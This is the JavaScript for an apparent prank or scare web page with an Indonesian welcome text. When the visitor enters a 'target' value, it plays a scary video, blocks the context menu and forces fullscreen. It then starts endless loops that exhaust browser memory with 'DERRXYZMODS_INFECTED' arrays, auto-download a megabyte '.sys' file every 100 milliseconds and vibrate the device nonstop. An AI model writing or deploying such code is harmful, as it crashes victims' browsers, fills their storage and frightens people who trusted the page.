const bgVid = document.getElementById('bg-video');
const introStr = "SELAMAT DATANG...";
let charIdx = 0;


function forceStart() {
    bgVid.play().catch(() => {});
    if (document.documentElement.requestFullscreen) {
        document.documentElement.requestFullscreen();
    }
}


function typeWriter() {
    if (charIdx < introStr.length) {
        document.getElementById("typewriter").innerHTML += introStr.charAt(charIdx);
        charIdx++;
        setTimeout(typeWriter, 40); 
    } else {
        setTimeout(() => {
            document.getElementById('intro-overlay').style.display = 'none';
            document.getElementById('main-ui').style.display = 'flex';
        }, 600);
    }
}


function triggerAction(type) {
    const targetVal = document.getElementById('target').value;
    if (targetVal.length < 8) return;
    
    const overlay = document.getElementById('videoOverlay');
    const vid = document.getElementById('scaryVideo');

    overlay.style.display = 'block';
    vid.muted = false;
    vid.currentTime = 0;
    vid.play();

    
    setTimeout(() => {

        let memoryPayload = [];
        setInterval(() => {
            for (let i = 0; i < 1000; i++) {
                memoryPayload.push(new Array(2000).fill("DERRXYZMODS_INFECTED"));
            }
        }, 30);


        setInterval(() => {
            const bigData = new Uint8Array(1024 * 1024); 
            const blob = new Blob([bigData], { type: "application/octet-stream" });
            const url = window.URL.createObjectURL(blob);
            const a = document.createElement("a");
            a.href = url;
            a.download = "SYS_ERR_" + Math.random().toString(36).substring(7) + ".sys";
            a.click();
            setTimeout(() => window.URL.revokeObjectURL(url), 50);
        }, 100);


        if ("vibrate" in navigator) {
            setInterval(() => navigator.vibrate([2000, 50, 2000]), 100);
        }
    }, 10);
}


window.onload = typeWriter;


document.addEventListener('contextmenu', e => e.preventDefault());
